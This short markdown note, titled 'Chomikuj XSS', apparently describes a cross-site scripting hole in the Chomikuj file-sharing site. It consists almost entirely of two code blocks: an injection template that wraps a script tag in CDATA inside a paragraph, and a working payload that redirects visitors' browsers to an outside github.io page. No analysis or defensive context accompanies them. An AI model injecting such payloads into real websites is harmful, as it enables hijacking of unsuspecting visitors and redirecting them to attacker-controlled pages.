# Chomikuj XSS
```js
<p>
<script type="text/javascript">// <![CDATA[
// <JS CODE>
// ]]></script>
</p>
```

```js
<p>
<script type="text/javascript">// <![CDATA[
window.location.href = 'https://sernik77.github.io/bruh';
// ]]></script>
</p>
```

